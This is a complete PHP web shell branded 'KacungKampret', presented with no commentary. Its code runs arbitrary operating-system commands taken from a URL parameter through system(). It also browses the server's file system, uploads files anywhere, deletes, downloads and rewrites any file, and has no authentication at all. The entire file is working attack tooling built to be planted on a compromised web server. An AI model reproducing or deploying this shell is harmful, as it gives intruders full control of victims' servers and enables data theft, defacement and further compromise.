<?php
error_reporting(0);
set_time_limit(0);
$p = isset($_GET['p'])?$_GET['p']:getcwd();
$p = str_replace('\\','/',$p);
$ps = explode('/',$p);
echo "<html><head><title>KacungKampret</title><style>body{background:#111;color:#0f0;font:13px monospace}a{color:#0f0;text-decoration:none}a:hover{color:#ff0}td{padding:2px 8px}tr:hover{background:#222}.g{color:#0f0}.r{color:#f00}.b{color:#88f}</style></head><body><h2>GARSEK KACUNG :: <a href='?p=/'>/</a>";
foreach($ps as $i=>$d){
if($d=='')continue;
echo "<a href='?p=";
for($j=0;$j<=$i;$j++){echo $ps[$j];if($j!=$i)echo'/';}
echo "'>$d</a>/";
}
$c = @$_GET['c'];
if($c){
echo "<hr><b>cmd:</b> $c<hr><pre>";
system($c);
echo "</pre><hr>";
}
if(@$_FILES['f']){
if(@copy($_FILES['f']['tmp_name'],$p.'/'.$_FILES['f']['name']))
echo "<b class='g'>OK</b> ".$_FILES['f']['name']."<br>";
else
echo "<b class='r'>FAIL</b><br>";
}
echo "<hr><form method=POST enctype='multipart/form-data'><input type=file name=f><input type=submit value=U></form><hr>";
echo "<table><tr><th>Name</th><th>Size</th><th>Perms</th><th>Action</th></tr>";
if(function_exists('scandir'))$d=@scandir($p);else{$d=[];if($h=@opendir($p)){while(($f=readdir($h))!==false)$d[]=$f;closedir($h);sort($d);}}
if(!is_array($d))$d=[];
foreach($d as $e){
if($e=='.'||$e=='..')continue;
$fp="$p/$e";
if(is_dir($fp)){
echo "<tr><td><a href='?p=$fp'>$e/</a></td><td>--</td><td>".substr(sprintf('%o',@fileperms($fp)),-4)."</td><td><a href='?p=$p&d=$fp' onclick='return confirm(\"Delete?\")'>del</a></td></tr>";
}}
foreach($d as $e){
$fp="$p/$e";
if(is_file($fp)){
$s=round(filesize($fp)/1024,2);if($s>1024)$s=round($s/1024,2).'M';else$s.='K';
echo "<tr><td><a href='?p=$p&e=$fp'>$e</a></td><td>$s</td><td>".substr(sprintf('%o',@fileperms($fp)),-4)."</td><td><a href='?p=$p&d=$fp' onclick='return confirm(\"Delete?\")'>del</a> <a href='?p=$p&dl=$fp'>dl</a></td></tr>";
}}
echo "</table>";
if(@$_GET['d']){$df=$_GET['d'];if(is_dir($df))@rmdir($df);else@unlink($df);echo"<script>location='?p=$p'</script>";}
if(@$_GET['dl']){header('Content-Type: application/octet-stream');header('Content-Disposition: attachment; filename="'.basename($_GET['dl']).'"');readfile($_GET['dl']);exit;}
if(@$_GET['e']){
$ef=$_GET['e'];
if(@$_POST['s']){
@file_put_contents($ef,$_POST['s']);
echo "<b class='g'>Saved</b><br>";
}
echo "<hr><form method=POST><textarea name=s rows=25 cols=100>".htmlspecialchars(@file_get_contents($ef))."</textarea><br><input type=submit value='Save'></form>";
}
echo "</body></html>";
?>
